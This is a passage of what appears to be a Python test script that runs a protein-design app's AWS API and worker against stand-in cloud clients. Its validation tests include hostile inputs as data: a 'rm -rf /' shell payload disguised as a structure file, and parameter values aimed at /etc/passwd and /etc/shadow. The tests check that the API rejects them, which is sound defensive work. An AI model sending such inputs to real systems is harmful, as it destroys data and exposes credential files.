"""Checks for the AWS side: the Lambda API, and the worker that drains the queue.

    python3 tools/check_cloud.py

Nothing here touches AWS, and boto3 does not have to be installed. Every client
is a stand-in built in this file, which is also the point: the stand-ins are
small enough to read, so what the code is asserted to do to DynamoDB, S3, SQS
and EC2 is written down here in a form you can check against an IAM policy.

The same pattern as the EC2 checks in tools/check_server.py, one layer up.
"""

from __future__ import annotations

import contextlib
import importlib
import io
import json
import hashlib
import math
import os
import re
import shutil
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tools"))

from proteincad import cloud_api  # noqa: E402
from proteincad import colab_worker as cw  # noqa: E402
from proteincad.api import ApiError  # noqa: E402
from proteincad import jobs  # noqa: E402

passed = 0
failed = 0


def check(label: str, condition: bool, detail: str = "") -> None:
    global passed, failed
    suffix = f"  ({detail})" if detail else ""
    if condition:
        passed += 1
        print(f"  ok   {label}{suffix}")
    else:
        failed += 1
        print(f"  FAIL {label}{suffix}")


def section(title: str) -> None:
    print(f"\n{title}")


from fake_aws import (  # noqa: E402
    Boom, FakeDynamo, FakeEc2, FakeKms, FakeS3, FakeSqs, NoCapacity, _plain, _value)

# ================================================================ the world


TARGET = (ROOT / "data" / "samples" / "1crn.pdb").read_text()

ENVIRONMENT = {
    "PROTEINCAD_TABLE": "proteincad-jobs",
    "PROTEINCAD_BUCKET": "proteincad-data",
    "PROTEINCAD_QUEUE": "https://sqs.example/queue",
    "PROTEINCAD_INSTANCE": "i-0abc123",
    "PROTEINCAD_REGION": "us-east-1",
    "PROTEINCAD_MAX_DESIGNS": "8",
    "PROTEINCAD_DAILY_JOBS": "3",
    "PROTEINCAD_CONCURRENT_JOBS": "2",
    "PROTEINCAD_GLOBAL_DAILY_JOBS": "5",
    "PROTEINCAD_FUNCTION": "submit",
    "PROTEINCAD_LAUNCH_TEMPLATE": "lt-0abc123",
    "PROTEINCAD_SUBNETS": "subnet-a,subnet-b,subnet-c",
    # Both, because the whole point of the setting is that there is a choice.
    # The first is the default, exactly as the stack writes it.
    "PROTEINCAD_INSTANCE_TYPES": "g4dn.xlarge,g6.xlarge",
    "PROTEINCAD_MACHINE_STARTS": "5",
    "PROTEINCAD_GLOBAL_DAILY_LAUNCHES": "20",
    "PROTEINCAD_IDLE_MINUTES": "15",
}

# The second fleet, which a deployment has only if it was asked for. Not in
# ENVIRONMENT above, deliberately: every check that does not name it is
# therefore a check of a deployment with one shape of machine, which is what
# every deployment of this was before stage three had a machine of its own --
# and the whole set passing without it is what says the feature is additive.
CPU_FLEET = {
    "PROTEINCAD_CPU_QUEUE": "https://sqs.example/cpu",
    "PROTEINCAD_CPU_LAUNCH_TEMPLATE": "lt-0cpu456",
    "PROTEINCAD_CPU_INSTANCE_TYPES": "c7i.2xlarge,c7i.4xlarge",
}


def _claims(user, email, verified):
    """The claims an id token would carry. Email only when the test says so,
    because an *access* token has a sub and no email -- which is exactly the
    way an owner silently becomes a guest, and worth being able to reproduce."""
    if not user:
        return {}
    out = {"sub": user}
    if email is not None:
        out["email"] = email
        out["email_verified"] = verified
    return out


def _request_with(user="user-one", email=None, verified=True):
    """A Request carrying the claims a token would, for testing tier_of."""
    return cloud_api.Request(
        method="POST", path="/design", query={}, body=b"{}",
        context={"user_id": user,
                 **({"email": email, "email_verified": verified}
                    if email is not None else {})})


class World:
    """One set of stand-ins, wired in and torn down again."""

    def __init__(self, full=(), over_quota=False, allowed=None, **overrides):
        self.dynamo = FakeDynamo()
        self.s3 = FakeS3()
        # The GPU lane is what `sqs.messages` means, whatever else is wired up.
        self.sqs = FakeSqs(default=ENVIRONMENT["PROTEINCAD_QUEUE"])
        self.ec2 = FakeEc2(full=full, over_quota=over_quota, allowed=allowed)
        self.kms = FakeKms()
        self.before = dict(os.environ)
        os.environ.update(ENVIRONMENT)
        os.environ.update(overrides)
        cloud_api.reset_clients()
        cloud_api.set_client("dynamodb", self.dynamo)
        cloud_api.set_client("s3", self.s3)
        cloud_api.set_client("sqs", self.sqs)
        cloud_api.set_client("ec2", self.ec2)
        cloud_api.set_client("kms", self.kms)

    def close(self):
        os.environ.clear()
        os.environ.update(self.before)
        cloud_api.reset_clients()

    def __enter__(self):
        return self

    def __exit__(self, *_):
        self.close()
        return False

    # -- driving the api --------------------------------------------------

    def call(self, method, path, body=None, user="user-one", function=None,
             email=None, verified=True, query=None):
        # Which Lambda is handling *this* request, and only this one. It used
        # to be left set afterwards, so the worker's own S3 writes were judged
        # against whichever function had last answered the browser.
        was = os.environ.get("PROTEINCAD_FUNCTION")
        os.environ["PROTEINCAD_FUNCTION"] = function or ENVIRONMENT["PROTEINCAD_FUNCTION"]
        event = {
            "version": "2.0",
            "rawPath": path,
            "requestContext": {
                "http": {"method": method, "path": path},
                "stage": "$default",
                "authorizer": {"jwt": {"claims": _claims(user, email, verified)}},
            },
            "body": json.dumps(body) if body is not None else None,
            "isBase64Encoded": False,
        }
        if query:
            event["queryStringParameters"] = dict(query)
        try:
            answer = cloud_api.handler(event, None)
        finally:
            if was is None:
                os.environ.pop("PROTEINCAD_FUNCTION", None)
            else:
                os.environ["PROTEINCAD_FUNCTION"] = was
        answer["json"] = json.loads(answer["body"])
        return answer

    def jobs_in_table(self):
        return [cloud_api.item_to_dict(item) for key, item in self.dynamo.items.items()
                if key[0].startswith("JOB#")]

    def counter(self, pk, kind="QUOTA"):
        item = self.dynamo.items.get((pk, kind + "#" + cloud_api.today()))
        return int(_value(item, "jobs") or 0) if item else 0

    def machine_is(self, state, of=cloud_api.GPU_FLEET, **fields):
        """Plant a machine record, as if one had been started.

        `of` is which machine: the card, or the one with no card in it. They
        are separate records under separate partition keys, which is what lets
        both exist at once.
        """
        fields.setdefault("heartbeat", cloud_api.now())
        fields.setdefault("instance_id", "i-000000000001")
        fields.setdefault("zone", "subnet-az")
        # What a worker announces about itself. Defaulted here because almost
        # every check wants a machine that behaves like one that booted from
        # the current deployment; a check about an older machine passes
        # `lanes=""` and gets one that drains only its own queue.
        fields.setdefault("lanes", of)
        self.dynamo.update_item(
            TableName="proteincad-jobs", Key=cloud_api.machine_key(of=of),
            **cloud_api.set_fields(state=state, **fields))

    def record(self, of=cloud_api.GPU_FLEET):
        """One machine's record as it stands, straight out of the table."""
        return cloud_api.item_to_dict(self.dynamo.items.get(
            (cloud_api.fleet(of)["pk"], "STATE"), {}))

    def model_is(self, name, state, **fields):
        """Plant a model record. Stamped with whichever machine is current
        unless the caller names another -- which is what the real worker does,
        and what makes a previous machine's record distinguishable."""
        if "instance_id" not in fields:
            current = cloud_api.item_to_dict(
                self.dynamo.items.get(("MACHINE", "STATE"), {}))
            fields["instance_id"] = current.get("instance_id", "")
        self.dynamo.update_item(
            TableName="proteincad-jobs", Key=cloud_api.model_key(name),
            **cloud_api.set_fields(state=state, **fields))


def spec(**overrides):
    base = {
        "version": 1,
        "kind": "binder",
        "mode": "binder",
        "model": "mock",
        "target": {"name": "1crn", "pdb": TARGET, "hotspots": ["A22", "A23"]},
        "binder": {"contigs": "", "lengthMin": 40, "lengthMax": 60},
        "run": {"numDesigns": 2, "seed": 1},
    }
    for key, value in overrides.items():
        if isinstance(value, dict) and isinstance(base.get(key), dict):
            base[key] = {**base[key], **value}
        else:
            base[key] = value
    return base


# ==================================================================== checks

print("proteinCAD cloud checks")

section("the routers")
with World() as world:
    everywhere = [(method, pattern.pattern)
                  for router in cloud_api.ROUTERS.values()
                  for method, pattern, _ in router.routes]
    check("no route can start the GPU",
          not any("gpu/start" in pattern for _, pattern in everywhere))
    check("no route can stop the GPU",
          not any("gpu/stop" in pattern for _, pattern in everywhere))
    costly = {(method, pattern.pattern) for method, pattern, _ in cloud_api.SUBMIT.routes}
    check("the routes that spend money or change the machine are on their own function",
          costly == {("POST", "^/design$"),
                     # Predicting a complex: a GPU run like the rest.
                     ("POST", "^/predict$"),
                     # Docking: a machine by the second, card or no card.
                     ("POST", "^/dock$"),
                     ("POST", "^/jobs/(?P<job_id>[^/]+)/designs/(?P<index>[^/]+)/predict$"),
                     ("POST", "^/jobs/(?P<job_id>[^/]+)/designs/(?P<index>[^/]+)/fold$"),
                     # Sequence design for a structure the caller assembled.
                     # On this function because it queues a GPU run like any
                     # other -- the agent in the browser reaches it, and an
                     # agent is exactly the caller that must not get a
                     # cheaper path to spending money than a person has.
                     ("POST", "^/fold$"),
                     # Stage three, both shapes. On this function for the same
                     # reason: out here the only machine is the GPU one, so
                     # scoring a site spends money even though PLACER would
                     # happily run on a CPU.
                     ("POST", "^/placer$"),
                     ("POST", "^/jobs/(?P<job_id>[^/]+)/designs/(?P<index>[^/]+)/placer$"),
                     ("POST", "^/machine/start$"),
                     ("POST", "^/machine/retire$"),
                     ("POST", "^/machine/models/(?P<name>[^/]+)$")},
          str(sorted(costly)))
    # And the free check is NOT on it: a dry run that counted against the
    # daily job allowance is a dry run nobody does.
    check("but validating a spec is free, so it is not one of them",
          not any("validate" in pattern for _, pattern in costly))
    check("and the read function cannot retire a machine either",
          world.call("POST", "/machine/retire", {}, function="api")["statusCode"] == 404)
    check("and the read function cannot start a machine",
          world.call("POST", "/machine/start", {}, function="api")["statusCode"] == 404)
    check("the read function cannot reach /design",
          world.call("POST", "/design", spec(), function="api")["statusCode"] == 404)
    check("the submit function cannot reach /jobs",
          world.call("GET", "/jobs", function="submit")["statusCode"] == 404)
    check("an unknown PROTEINCAD_FUNCTION is a 500, not a guess",
          world.call("GET", "/health", function="nonsense")["statusCode"] == 500)

section("health, which needs no token")
with World() as world:
    answer = world.call("GET", "/health", user=None, function="api")
    check("answers without a signed-in user", answer["statusCode"] == 200)
    check("names the runner the panel should offer",
          answer["json"]["runners"] == ["ec2"])
    check("says the deployment is hosted", answer["json"]["hosted"] is True)
    check("asks the panel for a sign-in control", answer["json"]["auth"] == "cognito")
    check("mentions nobody's jobs", "jobs" not in answer["json"])
    check("sends no CORS header of its own",
          not any(key.lower().startswith("access-control") for key in answer["headers"]))

section("the option catalogue")
with World() as world:
    answer = world.call("GET", "/design/options", function="api")
    check("serves the same catalogue as the local server",
          len(answer["json"]["options"]) == 44 and len(answer["json"]["modes"]) == 6,
          f"{len(answer['json']['options'])} options, {len(answer['json']['modes'])} modes")
    check("tells the panel the free-form box is off",
          answer["json"]["extra_allowed"] is False)

section("submitting a design")
with World() as world:
    answer = world.call("POST", "/design", spec())
    job = answer["json"]
    check("accepted", answer["statusCode"] == 200, job.get("error", ""))
    check("the job id is not guessable", len(job["id"]) == 32 and job["id"].isalnum())
    check("the shape is the one the viewer already reads",
          set(job) >= {"id", "status", "model", "kind", "mode", "progress", "stage", "total",
                       "error", "created", "elapsed", "target", "hotspots", "designs"})
    check("it starts queued", job["status"] == "queued")
    check("the spec went to S3, not onto the queue",
          ("proteincad-data", f"specs/{job['id']}.json") in world.s3.objects)
    check("the queue message is just a pointer",
          json.loads(world.sqs.messages[0]["Body"]) == {
              "job_id": job["id"], "spec_key": f"specs/{job['id']}.json"})
    check("the record is in DynamoDB", len(world.jobs_in_table()) == 1)
    check("a machine was launched for it", len(world.ec2.launched) == 1)
    stored = json.loads(world.s3.objects[("proteincad-data", f"specs/{job['id']}.json")])
    check("the runner is decided here, not by the caller", stored["model"] == "ec2")
    check("the target the model will see is the one that was sent",
          stored["target"]["pdb"] == TARGET)

section("what a job may ask for")
with World() as world:
    def answers(label, payload, status=400, contains=""):
        answer = world.call("POST", "/design", payload)
        message = answer["json"].get("error", "")
        ok = answer["statusCode"] == status and (not contains or contains in message.lower())
        check(label, ok, f"{answer['statusCode']}: {message[:90]}")

    answers("a structure that is too large is refused by size",
            spec(target={"pdb": "ATOM  " + "x" * (6 * 1024 * 1024)}), 413, "limit")
    answers("something that is not a structure is refused by shape",
            spec(target={"pdb": "#!/bin/sh\nrm -rf /\n" * 40}), 400, "pdb or mmcif")
    answers("a structure with no atoms is refused",
            spec(target={"pdb": "HEADER    NOTHING IN HERE\nEND\n"}), 400, "no atom")
    answers("an unknown protocol is refused",
            spec(mode="teleport"), 400, "protocol")
    answers("a setting outside its range is refused",
            spec(run={"steps": 99999}), 400)
    answers("a setting that is not in the catalogue at all is ignored, not run",
            spec(run={"numDesigns": 2, "inference.output_prefix": "/etc/passwd"}), 200)
    answers("free-form Hydra overrides are refused",
            spec(run={"numDesigns": 1, "extra": ["inference.ckpt_override_path=/etc/shadow"]}),
            400, "free-form")
    answers("a job with no design site is refused",
            spec(target={"hotspots": []}), 400, "design site")

    answer = world.call("POST", "/design", spec(run={"numDesigns": 5000}))
    job = world.jobs_in_table()[-1]
    check("the number of designs is capped, not refused",
          answer["statusCode"] == 200 and job["total"] == 8, f"total={job.get('total')}")

section("quotas")
with World(PROTEINCAD_DAILY_JOBS="2", PROTEINCAD_CONCURRENT_JOBS="9") as world:
    world.call("POST", "/design", spec())
    world.call("POST", "/design", spec())
    answer = world.call("POST", "/design", spec())
    check("the per-user daily cap refuses the third job", answer["statusCode"] == 429)
    check("and says when it comes back", "come back in" in answer["json"]["error"])
    check("the global counter was handed back", world.counter("GLOBAL") == 2,
          f"global={world.counter('GLOBAL')}")
    check("only two jobs exist", len(world.jobs_in_table()) == 2)

with World(PROTEINCAD_GLOBAL_DAILY_JOBS="1", PROTEINCAD_CONCURRENT_JOBS="9") as world:
    world.call("POST", "/design", spec(), user="user-one")
    answer = world.call("POST", "/design", spec(), user="user-two")
    check("the global cap refuses a second user's job", answer["statusCode"] == 429)
    check("and says the limit is shared", "everyone" in answer["json"]["error"])
    check("the refused user was not charged for it",
          world.counter("USER#user-two") == 0)

with World(PROTEINCAD_CONCURRENT_JOBS="1") as world:
    world.call("POST", "/design", spec())
    answer = world.call("POST", "/design", spec())
    check("the concurrency cap refuses the second job", answer["statusCode"] == 429)
    check("both counters were handed back",
          world.counter("GLOBAL") == 1 and world.counter("USER#user-one") == 1,
          f"global={world.counter('GLOBAL')} user={world.counter('USER#user-one')}")

with World() as world:
    world.call("POST", "/design", spec(mode="teleport"))
    check("a job refused for being malformed costs nobody a slot",
          world.counter("GLOBAL") == 0 and world.counter("USER#user-one") == 0)

section("other people's jobs")
with World(PROTEINCAD_CONCURRENT_JOBS="9") as world:
    mine = world.call("POST", "/design", spec(), user="user-one")["json"]["id"]
    theirs = world.call("POST", "/design", spec(), user="user-two")["json"]["id"]

    listing = world.call("GET", "/jobs", user="user-one", function="api")["json"]
    check("a listing shows only the caller's jobs",
          [job["id"] for job in listing["jobs"]] == [mine])
    check("and what is left of their allowance",
          listing["quota"]["used"] == 1 and listing["quota"]["daily"] == 3)

    answer = world.call("GET", f"/jobs/{theirs}", user="user-one", function="api")
    check("somebody else's job reads as missing, not as forbidden",
          answer["statusCode"] == 404 and "no job" in answer["json"]["error"])
    answer = world.call("GET", f"/jobs/{theirs}/designs/0", user="user-one", function="api")
    check("and so does a design inside it", answer["statusCode"] == 404)
    answer = world.call("POST", f"/jobs/{theirs}/cancel", user="user-one", function="api")
    check("and cancelling it is refused", answer["statusCode"] == 404)
    answer = world.call("POST", f"/jobs/{theirs}/designs/0/fold", {}, user="user-one")
    check("and so is folding it", answer["statusCode"] == 404)

section("results come back as short-lived links")
with World() as world:
    job_id = world.call("POST", "/design", spec())["json"]["id"]
    # Stand in for the worker having finished.
    world.s3.objects[("proteincad-data", f"results/{job_id}/design_000.pdb")] = TARGET.encode()
    world.dynamo.update_item(
        TableName="proteincad-jobs", Key=cloud_api.job_key(job_id),
        **cloud_api.set_fields(status="done", progress=1, designs=[
            {"name": "design_1", "metrics": {"residues": 46}, "atoms": 327,
             "key": f"results/{job_id}/design_000.pdb"}]))

    answer = world.call("GET", f"/jobs/{job_id}/designs/0", function="api")
    check("a design answers with a link and a name",
          answer["statusCode"] == 200 and "url" in answer["json"]
          and answer["json"]["name"] == "design_1")
    check("the link expires", world.s3.signed[0][2] == 300, str(world.s3.signed[0]))
    check("the link is for that design and nothing else",
          world.s3.signed[0][1] == f"results/{job_id}/design_000.pdb")
    check("the bucket key is not handed to the browser",
          "key" not in world.call("GET", f"/jobs/{job_id}",
                                  function="api")["json"]["designs"][0])
    check("a design that does not exist is a 404",
          world.call("GET", f"/jobs/{job_id}/designs/9", function="api")["statusCode"] == 404)
    check("a design index that is not a number is a 400",
          world.call("GET", f"/jobs/{job_id}/designs/x", function="api")["statusCode"] == 400)

section("cancelling")
with World(PROTEINCAD_CONCURRENT_JOBS="9") as world:
    queued = world.call("POST", "/design", spec())["json"]["id"]
    answer = world.call("POST", f"/jobs/{queued}/cancel", function="api")
    check("a queued job is cancelled outright", answer["json"]["status"] == "cancelled")

    running = world.call("POST", "/design", spec())["json"]["id"]
    world.dynamo.update_item(TableName="proteincad-jobs", Key=cloud_api.job_key(running),
                             **cloud_api.set_fields(status="running"))
    answer = world.call("POST", f"/jobs/{running}/cancel", function="api")
    check("a running job is flagged, for the worker to notice",
          answer["json"]["status"] == "running"
          and _value(world.dynamo.items[("JOB#" + running, "JOB")], "cancel") is True)

    done = world.call("POST", "/design", spec())["json"]["id"]
    world.dynamo.update_item(TableName="proteincad-jobs", Key=cloud_api.job_key(done),
                             **cloud_api.set_fields(status="done"))
    before = len(world.dynamo.calls)
    world.call("POST", f"/jobs/{done}/cancel", function="api")
    check("cancelling a finished job writes nothing",
          not any(call[0] == "update_item" for call in world.dynamo.calls[before:]))

section("the second stage")
with World(PROTEINCAD_CONCURRENT_JOBS="9") as world:
    job_id = world.call("POST", "/design", spec())["json"]["id"]
    # A whole backbone, not a C-alpha trace: what stage two is given is what a
    # diffusion model drew, which has N, CA, C and O on every residue. A trace
    # is refused by `ca_only_problem` now, because no sequence designer can read
    # one -- so a trace here would be testing a job the app does not accept.
    backbone = "\n".join(
        "ATOM  %5d  %-3s GLY A%4d    %8.3f%8.3f%8.3f  1.00  0.00           %s"
        % (i * 4 + n + 1, name, i + 1, i * 3.8 + n * 0.5, 0.0, 0.0, name[0])
        for i in range(24) for n, name in enumerate(("N", "CA", "C", "O")))
    world.s3.objects[("proteincad-data", f"results/{job_id}/design_000.pdb")] = \
        (backbone + "\nEND\n").encode()
    world.dynamo.update_item(
        TableName="proteincad-jobs", Key=cloud_api.job_key(job_id),
        **cloud_api.set_fields(status="done", progress=1, designs=[
            {"name": "design_1", "metrics": {}, "atoms": 24,
             "key": f"results/{job_id}/design_000.pdb"}]))

    answer = world.call("POST", f"/jobs/{job_id}/designs/0/fold", {"numDesigns": 4})
    check("a fold is accepted", answer["statusCode"] == 200, answer["json"].get("error", ""))
    fold = answer["json"]
    check("it is a second job, not a change to the first", fold["id"] != job_id)
    check("and it knows it is a fold", fold["kind"] == "fold")
    stored = json.loads(world.s3.objects[("proteincad-data", f"specs/{fold['id']}.json")])
    check("the complex was built here from the target and the backbone",
          stored["complex"]["pdb"].count("ATOM") > 24)
    check("it remembers which design it came from",
          stored["source"]["job"] == job_id and stored["source"]["design"] == 0)
    check("a fold is charged like any other GPU job", world.counter("USER#user-one") == 2)

section("when AWS will not play")
with World() as world:
    world.sqs.fail = True
    answer = world.call("POST", "/design", spec())
    check("a queue that refuses the message is a 502", answer["statusCode"] == 502)
    stranded = world.jobs_in_table()
    check("the job is marked failed rather than left queued forever",
          len(stranded) == 1 and stranded[0]["status"] == "failed",
          stranded[0]["status"] if stranded else "no record")
    check("and it says why", "could not be queued" in (stranded[0]["error"] if stranded else ""))
    check("the caller is not charged for it", world.counter("USER#user-one") == 0)

with World() as world:
    class Sulking:
        def start_instances(self, **_):
            raise Boom("UnauthorizedOperation")

        def __getattr__(self, name):
            raise Boom(name)

    cloud_api.set_client("ec2", Sulking())
    answer = world.call("POST", "/design", spec())
    check("an instance that will not start does not lose the job",
          answer["statusCode"] == 200 and len(world.jobs_in_table()) == 1)
    check("and the message is on the queue for the five-minute waker to find",
          len(world.sqs.messages) == 1)

section("the machine: starting one")
with World() as world:
    view = world.call("GET", "/machine", function="api")["json"]
    check("with nothing running, the machine is gone", view["state"] == "gone")
    check("and nothing was launched to find that out", world.ec2.launched == [])
    check("every model reads as absent",
          [m["state"] for m in view["models"]] == ["absent"] * len(cw.MODELS))
    # Retiring is not stopping. The panel may offer to ask a machine to stand
    # down at a moment of its own choosing; it may never be given a way to end
    # one under somebody else's running job, and nothing in the account has the
    # permission to do that anyway.
    check("the panel is told there is no stop button and no terminate",
          view["controls"]["stop"] is False and view["controls"]["terminate"] is False,
          str(view["controls"]))
    check("but it may ask a machine to retire",
          view["controls"]["retire"] is True)

    answer = world.call("POST", "/machine/start")
    check("starting one works", answer["statusCode"] == 200, answer["json"].get("error", ""))
    check("exactly one instance was launched", len(world.ec2.launched) == 1)
    check("in the first zone that had room", world.ec2.launched[0]["SubnetId"] == "subnet-a")
    check("from the configured launch template",
          world.ec2.launched[0]["LaunchTemplate"]["LaunchTemplateId"] == "lt-0abc123")
    check("and it was tagged",
          {"Key": "proteincad:role", "Value": "worker"} in world.ec2.launched[0]["Tags"])
    check("the record says booting", answer["json"]["state"] == "booting")
    check("and names the instance", answer["json"]["instance"] == "i-000000000001")

    again = world.call("POST", "/machine/start", user="user-two")
    check("somebody else pressing Start does not launch a second one",
          len(world.ec2.launched) == 1)
    check("they are shown the machine that is already there",
          again["json"]["instance"] == "i-000000000001")
    check("and it did not cost them a start", world.counter("USER#user-two", "STARTS") == 0)

section("a machine that died without saying so can be replaced")
with World() as world:
    # An instance that goes away without announcing it -- a crash, a hardware
    # fault, a terminate-instances by hand -- leaves the record saying `ready`
    # with a heartbeat that simply stops. live() calls that dead after
    # MACHINE_STALE, so the panel shows `gone` and offers a Start button.
    #
    # The launch lock used to hold its own, longer rule (LAUNCH_STALE), so for
    # the eight minutes between the two thresholds that button did nothing at
    # all and said nothing either: no launch, no error, a payload that still
    # read `gone`. The two rules are now one.
    world.machine_is("ready", heartbeat=cloud_api.now() - (cloud_api.MACHINE_STALE + 30))
    view = world.call("GET", "/machine", function="api")["json"]
    check("the panel is told the machine is gone", view["state"] == "gone", view["state"])

    answer = world.call("POST", "/machine/start")
    check("and pressing Start actually launches one",
          len(world.ec2.launched) == 1, str(len(world.ec2.launched)))
    check("the answer says booting rather than gone",
          answer["json"]["state"] == "booting", answer["json"]["state"])

    # The other side of the same rule: a record live() still believes in must
    # not be launched over, or a slow heartbeat becomes a second GPU.
    with World() as busy:
        busy.machine_is("ready", heartbeat=cloud_api.now() - 5)
        busy.call("POST", "/machine/start")
        check("a machine still beating is not replaced", len(busy.ec2.launched) == 0,
              str(len(busy.ec2.launched)))

section("weights left behind by a machine that is gone")
with World() as world:
    # The machine running now is not the one that downloaded these. Its instance
    # store was created empty minutes ago, so nothing is on it -- whatever the
    # records say.
    world.machine_is("ready", instance_id="i-000000000002")
    world.model_is("rfdiffusion", "ready", instance_id="i-000000000001")

    view = world.call("GET", "/machine", function="api")["json"]
    rfdiffusion = next(m for m in view["models"] if m["id"] == "rfdiffusion")
    check("the panel does not claim weights that went with the old disk",
          rfdiffusion["state"] == "absent", rfdiffusion["state"])

    # And the button it therefore offers has to work. want_model used to read
    # the raw record -- `ready` -- and return without writing, so the press did
    # nothing at all: no download, no error, and a row that stayed `absent`
    # for ever while the panel said it had asked.
    world.call("POST", "/machine/models/rfdiffusion")
    after = world.call("GET", "/machine", function="api")["json"]
    asked = next(m for m in after["models"] if m["id"] == "rfdiffusion")
    check("and pressing Download actually asks for it",
          asked["state"] == "wanted", asked["state"])
    check("stamped with the machine it was asked of, so it stays visible",
          _value(world.dynamo.items[("MACHINE", "MODEL#rfdiffusion")], "instance_id")
          == "i-000000000002")

section("two people at once get one machine")
with World() as world:
    # The race, made deterministic: both callers read "no machine", then both
    # try to take the lock. Only the conditional write can decide.
    seen = []
    real = cloud_api.read_machine
    stale = {"state": {}}

    def frozen(of=cloud_api.GPU_FLEET):
        seen.append(1)
        return stale if len(seen) <= 2 else real(of)

    cloud_api.read_machine = frozen
    try:
        first = world.call("POST", "/machine/start", user="user-one")
        second = world.call("POST", "/machine/start", user="user-two")
    finally:
        cloud_api.read_machine = real

    check("both calls succeeded",
          first["statusCode"] == 200 and second["statusCode"] == 200)
    check("but only one instance exists", len(world.ec2.launched) == 1,
          str(len(world.ec2.launched)))
    check("and only one of them was charged a start",
          world.counter("USER#user-one", "STARTS") + world.counter("USER#user-two", "STARTS") == 1)

section("an account limit, which is not a zone with no room")
with World(over_quota=True) as world:
    answer = world.call("POST", "/machine/start")
    check("the account limit is a 429, not a 500", answer["statusCode"] == 429,
          str(answer["statusCode"]))
    message = answer["json"]["error"]
    check("and it says the retry will not help on its own",
          "will not help" in message, message[:80])
    check("it names the quota to raise and what it is counted in",
          "Running On-Demand G and VT instances" in message and "vCPUs" in message)
    check("it mentions the instance that is still shutting down, which is the usual cause",
          "shutting down" in message)
    check("and it says what headroom would stop it happening",
          "8 lets a replacement start" in message, message[-90:])

with World(over_quota=True) as world:
    # The other case, and the one the panel could not tell apart before: a
    # machine that has just gone is a wait, not a support request. The worker
    # announces GONE on its way down, so the record knows -- no call to EC2.
    world.machine_is("gone", heartbeat=cloud_api.now() - 40, instance_id="")
    answer = world.call("POST", "/machine/start")
    message = answer["json"]["error"]
    check("a machine that has just gone is reported as a wait",
          "not finished terminating" in message, message[:70])
    check("and it says how long ago, so the wait has a shape",
          "40s ago" in message, message[:160])
    check("it does not send them to Service Quotas for a wait",
          "nothing needs changing" in message)

with World(over_quota=True) as world:
    # The state the record is actually in when somebody presses Start twice
    # while one instance is shutting down: the first press failed, so the
    # record says `failed`, not `gone`. That is exactly when the hint is
    # wanted, and it used to be exactly when it did not appear.
    world.machine_is("failed", heartbeat=cloud_api.now() - 30, instance_id="")
    message = world.call("POST", "/machine/start")["json"]["error"]
    check("a Start refused moments ago also reads as a wait",
          "not finished terminating" in message, message[:70])

with World(over_quota=True) as world:
    # A goodbye from last week is not this launch's problem.
    world.machine_is("gone", heartbeat=cloud_api.now() - 100000, instance_id="")
    message = world.call("POST", "/machine/start")["json"]["error"]
    check("an old goodbye is not mistaken for a machine on its way out",
          "has not finished terminating" not in message, message[:70])
    # One zone, not three: the limit is on the account, so the other two have
    # exactly the same answer and trying them is pure latency.
    check("only one zone was tried, because the others would say the same",
          len([c for c in world.ec2.calls if c[0] == "run"]) == 1,
          str(world.ec2.calls))
    check("nothing was launched", world.ec2.launched == [])
    check("and the start was refunded", world.counter("USER#user-one", "STARTS") == 0)

section("a zone with no room")
with World(full={"subnet-a"}) as world:
    world.call("POST", "/machine/start")
    check("a full zone is tried and passed over",
          [c for c in world.ec2.calls if c[0] == "run"] == [("run", "subnet-a"), ("run", "subnet-b")])
    check("and the instance lands in the next one",
          world.ec2.launched[0]["SubnetId"] == "subnet-b")

with World(full={"subnet-a", "subnet-b"}) as world:
    world.call("POST", "/machine/start")
    check("two full zones still ends in a machine",
          len(world.ec2.launched) == 1 and world.ec2.launched[0]["SubnetId"] == "subnet-c")

with World(full={"subnet-a", "subnet-b", "subnet-c"}) as world:
    answer = world.call("POST", "/machine/start")
    check("all zones full is a 503, not a 500", answer["statusCode"] == 503)
    check("and the message says it is AWS being full, not us",
          "to spare in any of the 3 zones" in answer["json"]["error"]
          and "Nothing is wrong here" in answer["json"]["error"],
          answer["json"]["error"][:100])
    check("the panel can still explain it after a reload",
          "to spare" in world.call("GET", "/machine", function="api")["json"]["error"])
    check("nothing was launched", world.ec2.launched == [])
    check("never at a different instance type",
          all(not c["Overrides"] for c in world.ec2.launched))
    check("the start was refunded", world.counter("USER#user-one", "STARTS") == 0)
    check("and so was the global one", world.counter("MACHINE", "LAUNCHES") == 0)
    check("the lock was released, so the next press may try again",
          world.call("POST", "/machine/start")["statusCode"] == 503)

section("a machine that went away")
with World() as world:
    world.machine_is("ready", heartbeat=cloud_api.now())
    world.model_is("rfdiffusion", "ready", bytes=3_900_000_000, total=3_900_000_000)
    view = world.call("GET", "/machine", function="api")["json"]
    check("a machine that is beating reads as ready", view["state"] == "ready")
    check("and a downloaded model reads as ready",
          [m for m in view["models"] if m["id"] == "rfdiffusion"][0]["state"] == "ready")

    # Weights sit on the instance store, which dies with the instance. The
    # records do not, so a new machine used to inherit the last one's claims
    # and report a full set of models on a disk created empty a minute ago.
    world.machine_is("ready", instance_id="i-old")
    world.model_is("rfdiffusion", "ready", bytes=1, total=1, instance_id="i-old")
    check("a model downloaded by THIS machine reads as ready",
          [m for m in world.call("GET", "/machine", function="api")["json"]["models"]
           if m["id"] == "rfdiffusion"][0]["state"] == "ready")

    world.machine_is("ready", instance_id="i-new")
    view = world.call("GET", "/machine", function="api")["json"]
    check("a model the PREVIOUS machine downloaded does not",
          [m for m in view["models"] if m["id"] == "rfdiffusion"][0]["state"] == "absent",
          "its disk was destroyed with the instance")
    check("and its byte count goes with it",
          [m for m in view["models"] if m["id"] == "rfdiffusion"][0]["bytes"] == 0)

    world.machine_is("ready", heartbeat=cloud_api.now() - 600)
    view = world.call("GET", "/machine", function="api")["json"]
    check("one that stopped beating reads as gone, not as ready", view["state"] == "gone")

    # A boot is held to a looser rule than a running worker, but it is still a
    # rule about beats rather than a guess at how long a boot takes. The boot
    # script beats every twenty seconds for its whole length -- the steps are
    # minutes apart, so without that the record would go untouched through the
    # image pull and the only thing keeping a healthy machine alive would be a
    # window long enough to cover the slowest boot imaginable. Which is also
    # how long a boot that had actually died went on looking like one that had
    # not: terminate a booting instance and the panel insisted for ten minutes.
    world.machine_is("booting", heartbeat=cloud_api.now() - 200)
    check("a boot that is still beating is still booting",
          world.call("GET", "/machine", function="api")["json"]["state"] == "booting")
    world.machine_is("booting", heartbeat=cloud_api.now() - 60)
    check("and one beating a moment ago certainly is",
          world.call("GET", "/machine", function="api")["json"]["state"] == "booting")
    # Twelve missed beats. Something has gone, and saying so is what puts the
